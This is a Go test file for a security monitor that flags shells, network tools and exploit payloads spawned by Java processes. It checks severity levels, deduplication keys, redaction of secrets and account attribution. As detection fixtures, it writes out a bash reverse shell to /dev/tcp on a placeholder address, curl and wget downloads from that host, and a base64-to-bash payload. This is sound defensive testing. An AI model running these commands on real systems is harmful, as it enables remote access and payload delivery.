		{name: "child exec'd again", procs: javaTestProcs(javaProc{exe: "/usr/bin/curl", uid: 1001, ppid: 4000, comm: "curl", argv: []string{"curl", "http://192.0.2.10/x"}}),
			start: shellStart, want: &want{sev: alert.Warning, key: "uid:1001:shell", contains: []string{"cmdline: not captured"}, excludes: []string{"192.0.2.10"}}},
		{name: "tool, child gone", procs: javaTestProcs(javaProc{}), start: JavaChildStart{PID: 4100, PPID: 4000, UID: 1001, Program: "/usr/bin/curl", Comm: "curl", Thread: testJVMThread},
			want: &want{sev: alert.High, key: "uid:1001:tool:curl", message: "Java process started a network tool: /usr/bin/curl (PID 4100)", contains: []string{"cmdline: not captured", "Reason: network tool curl"}, excludes: []string{"Build servers"}}},
		{name: "reverse shell", procs: javaTestProcs(javaProc{exe: "/usr/bin/dash", uid: 1001, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "bash -i >& /dev/tcp/192.0.2.10/4444 0>&1"}}), start: shellStart,
			want: &want{sev: alert.High, key: "uid:1001:payload", message: "Java process started a reverse shell or exploit payload: /bin/sh (PID 4100)", contains: []string{"Reason: network redirect /dev/tcp"}}},
		{name: "JSP shell", procs: javaTestProcs(javaProc{exe: "/usr/bin/dash", uid: 1001, ppid: 4000, comm: "sh", argv: []string{"/bin/sh"}}), start: shellStart,
			want: &want{sev: alert.High, key: "uid:1001:payload"}},
		{name: "shell running curl", procs: javaTestProcs(javaProc{exe: "/usr/bin/dash", uid: 1001, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "curl -s -o /var/tmp/a http://192.0.2.10/a"}}), start: shellStart,
			want: &want{sev: alert.High, key: "uid:1001:tool:curl", message: "Java process started a shell running a network tool: /bin/sh (PID 4100)", contains: []string{"Reason: command runs curl"}}},
		{name: "secret in command", procs: javaTestProcs(javaProc{exe: "/usr/bin/dash", uid: 1001, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "mysql --password=hunter2 db"}}), start: shellStart,
			want: &want{sev: alert.Warning, key: "uid:1001:shell", excludes: []string{"hunter2"}}},
		{name: "header token in command", procs: javaTestProcs(javaProc{exe: "/usr/bin/dash", uid: 1001, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "curl -sf -H 'Authorization: Bearer fixture123' https://203.0.113.5/api"}}), start: shellStart,
			want: &want{sev: alert.High, key: "uid:1001:tool:curl", excludes: []string{"fixture123"}}},
		{name: "BusyBox wget", procs: javaTestProcs(javaProc{exe: "/bin/busybox", uid: 1001, ppid: 4000, comm: "busybox", argv: []string{"busybox", "wget", "http://192.0.2.10/x"}}),
			start: JavaChildStart{PID: 4100, PPID: 4000, UID: 1001, Program: "/bin/busybox", Comm: "busybox"},
			want:  &want{sev: alert.High, key: "uid:1001:tool:wget", excludes: []string{"thread:"}}},
		{name: "BusyBox gone", procs: javaTestProcs(javaProc{}), start: JavaChildStart{PID: 4100, PPID: 4000, UID: 1001, Program: "/bin/busybox", Comm: "busybox"},
			want: &want{sev: alert.Warning, key: "uid:1001:shell", contains: []string{"cmdline: not captured"}}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			withJavaProcs(t, tc.procs)
			lookups := 0
			lookup := func() string {
				lookups++
				if !tc.cache {
					t.Errorf("cache consulted")
				}
				return tc.cached
			}
			if tc.noCache {
				lookup = nil
			}
			f := InspectJavaChild(tc.start, lookup)
			if tc.want == nil {
				if f != nil {
					t.Fatalf("finding %+v, want none", *f)
				}
				return
			}
			if f == nil {
				t.Fatal("no finding")
			}
			w := tc.want
			if f.Check != JavaSpawnedShellCheck {
				t.Errorf("check %q", f.Check)
			}
			if f.Severity != w.sev || f.DedupKey != w.key || f.PID != tc.start.PID {
				t.Errorf("finding %s key %q pid %d, want %s key %q pid %d", f.Severity, f.DedupKey, f.PID, w.sev, w.key, tc.start.PID)
			}
			if w.message != "" && f.Message != w.message {
				t.Errorf("message %q, want %q", f.Message, w.message)
			}
			text := f.Message + "\n" + f.Details
			for _, s := range w.contains {
				if !strings.Contains(f.Details, s) {
					t.Errorf("details lack %q:\n%s", s, f.Details)
				}
			}
			for _, s := range w.excludes {
				if strings.Contains(text, s) {
					t.Errorf("finding contains %q:\n%s", s, text)
				}
			}
			if f.FilePath != "" || f.SourceIP != "" || len(f.WriterChain) != 0 {
				t.Errorf("finding names a file %q, address %q or stop chain %v", f.FilePath, f.SourceIP, f.WriterChain)
			}
			if f.Timestamp.IsZero() || f.Process == nil || f.Process.PID != 4100 || f.Process.PPID != tc.start.PPID || f.Process.UID != tc.start.UID {
				t.Errorf("timestamp %v process %+v", f.Timestamp, f.Process)
			}
			if lookups != w.lookups {
				t.Errorf("cache consulted %d times, want %d", lookups, w.lookups)
			}
		})
	}
}

// A shell left running and the JVM it came from are found by the poller on
// hosts without the live exec monitor, a JVM running as root included; each
// class reports once per account.
func TestCheckJavaSpawnedShells(t *testing.T) {
	procs := map[int]javaProc{
		200: {exe: testJVMExe, uid: 1001, ppid: 1, comm: "java", argv: []string{"java", "-jar", "app.jar"}},
		201: {exe: "/usr/bin/dash", uid: 1001, ppid: 200, comm: "sh", argv: []string{"sh", "-c", "id"}},
		202: {exe: "/usr/bin/curl", uid: 1001, ppid: 200, comm: "curl", argv: []string{"curl", "-s", "http://192.0.2.10/x"}},
		203: {exe: "/usr/bin/dash", uid: 1001, ppid: 300, comm: "sh", argv: []string{"sh", "-c", "id"}},
		204: {exe: "/usr/bin/dash", uid: 0, ppid: 400, comm: "sh", argv: []string{"sh", "-c", "id"}},
		205: {exe: "/usr/bin/dash", uid: 1001, ppid: 200, comm: "sh", argv: []string{"sh", "-c", "id"}},
		206: {exe: "/usr/bin/dash", uid: 1001, ppid: 200, comm: "sh", argv: []string{"/bin/sh"}},
		207: {exe: "/usr/bin/curl", uid: 0, ppid: 400, comm: "curl", argv: []string{"curl", "-s", "http://192.0.2.10/x"}},
		208: {exe: "/usr/bin/dash", uid: 0, ppid: 500, comm: "sh", argv: []string{"sh", "-c", "id"}},
		300: {exe: "/opt/cpanel/ea-php81/root/usr/sbin/php-fpm", uid: 1001, ppid: 1, comm: "php-fpm"},
		400: {exe: testJVMExe, uid: 0, ppid: 1, comm: "java", argv: []string{"java", "-jar", "app.jar"}},
		500: {exe: "/usr/sbin/crond", uid: 0, ppid: 1, comm: "crond"},
	}
	withJavaProcs(t, procs)
	got := CheckJavaSpawnedShells(context.Background(), &config.Config{}, nil)
	byKey := map[string]alert.Finding{}
	for _, f := range got {
		byKey[f.DedupKey] = f
	}
	if len(got) != 5 || len(byKey) != 5 {
		t.Fatalf("findings %+v, want five distinct keys", got)
	}
	for key, want := range map[string]struct {
		sev alert.Severity
		pid int
	}{
		"uid:1001:shell":     {alert.Warning, 201},
		"uid:1001:tool:curl": {alert.High, 202},
		"uid:1001:payload":   {alert.High, 206},
		"uid:0:shell":        {alert.Warning, 204},
		"uid:0:tool:curl":    {alert.High, 207},
	} {
		f, ok := byKey[key]
		if !ok || f.Severity != want.sev || f.PID != want.pid {
			t.Errorf("key %s: finding %+v, want %s from PID %d", key, f, want.sev, want.pid)
		}
		if !strings.Contains(f.Details, "program: "+procs[want.pid].exe) {
			t.Errorf("key %s: details do not name the resolved program:\n%s", key, f.Details)
		}
	}

	t.Run("cancelled", func(t *testing.T) {
		fs := withJavaProcs(t, procs)
		ctx, cancel := context.WithCancel(context.Background())
		defer cancel()
		cancelledAt := -1
		fs.onRead = func(name string) {
			if name == "/proc/201/exe" && cancelledAt < 0 {
				cancel()
				cancelledAt = len(fs.reads)
			}
		}
		if got := CheckJavaSpawnedShells(ctx, &config.Config{}, nil); got != nil {
			t.Fatalf("cancelled scan returned %+v", got)
		}
		if cancelledAt < 0 {
			t.Fatal("scan never reached the first child")
		}
		for _, name := range fs.reads[cancelledAt:] {
			if !strings.HasPrefix(name, "/proc/201/") {
				t.Errorf("read %s after the cancel", name)
			}
		}
	})
}

func TestJavaSpawnedShellFindingStampsOwner(t *testing.T) {
	root := t.TempDir()
	withAccountHomeRoots(t, root)
	writePasswdFixture(t, root)
	for uid, owner := range map[int]string{1001: "alice", 1002: "bob", 65534: "", 4242: "", 0: ""} {
		withJavaProcs(t, map[int]javaProc{
			4000: {exe: testJVMExe, uid: uid, ppid: 1, comm: "java"},
			4100: {exe: "/usr/bin/dash", uid: uid, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "cd " + filepath.Join(root, "alice", "project")}},
		})
		f := InspectJavaChild(JavaChildStart{PID: 4100, PPID: 4000, UID: uid, Program: "/bin/sh", Comm: "sh"}, nil)
		if f == nil {
			t.Fatalf("uid %d: no finding", uid)
		}
		if f.TenantID != owner || f.Process.Account != owner || extractAccountFromFinding(*f) != owner {
			t.Errorf("uid %d: tenant %q, correlation owner %q, want %q", uid, f.TenantID, extractAccountFromFinding(*f), owner)
		}
	}
}

// A second login for uid 0 can have a home under the hosting root.
func TestJavaRootLoginStaysUnattributed(t *testing.T) {
	root := t.TempDir()
	withAccountHomeRoots(t, root)
	passwd := filepath.Join(t.TempDir(), "passwd")
	if err := os.WriteFile(passwd, []byte("operator:x:0:0::"+filepath.Join(root, "operator")+":/bin/sh\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(swapDefaultUIDCacheForTest(passwd))
	f := javaChildFinding(JavaChildStart{PID: 20, PPID: 10, UID: 0, Program: "/bin/sh"}, testJVMExe, nil, javaVerdict{severity: alert.Warning, class: "shell"})
	if f.Process.User != "operator" || f.TenantID != "" || f.Process.Account != "" || extractAccountFromFinding(*f) != "" {
		t.Fatalf("uid 0 attributed to a hosting account: %+v", f.Process)
	}
}

// A dismissed build Warning must not hide an attack from the same account:
// each class has its own key. The lapse of the dismissal itself is pinned in
// the state package, whose clock this package cannot move.
func TestJavaShellDismissalLeavesPayloadAlerting(t *testing.T) {
	st, err := state.Open(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() })
	judge := func(child javaProc, program, comm string) alert.Finding {
		t.Helper()
		withJavaProcs(t, javaTestProcs(child))
		f := InspectJavaChild(JavaChildStart{PID: 4100, PPID: 4000, UID: 1001, Program: program, Comm: comm}, nil)
		if f == nil {
			t.Fatalf("no finding for %s %v", program, child.argv)
		}
		return *f
	}
	build := judge(javaProc{exe: "/usr/bin/dash", uid: 1001, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "make"}}, "/bin/sh", "sh")
	st.Update([]alert.Finding{build})
	st.DismissFinding(build.Key())

	again := judge(javaProc{exe: "/usr/bin/dash", uid: 1001, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "make test"}}, "/bin/sh", "sh")
	payload := judge(javaProc{exe: "/usr/bin/dash", uid: 1001, ppid: 4000, comm: "sh", argv: []string{"sh", "-c", "echo aGVsbG8= | base64 -d | bash"}}, "/bin/sh", "sh")
	tool := judge(javaProc{exe: "/usr/bin/curl", uid: 1001, ppid: 4000, comm: "curl", argv: []string{"curl", "-s", "http://192.0.2.10/x"}}, "/usr/bin/curl", "curl")
	if again.Key() != build.Key() || payload.Key() == build.Key() || tool.Key() == build.Key() || tool.Key() == payload.Key() {
		t.Fatalf("keys build %q again %q payload %q tool %q", build.Key(), again.Key(), payload.Key(), tool.Key())
	}
	got := st.FilterNew([]alert.Finding{again, payload, tool})
	if len(got) != 2 || got[0].Key() != payload.Key() || got[1].Key() != tool.Key() {
		t.Fatalf("after dismissing the build shell, new = %+v; want the payload and the tool", got)
	}
}
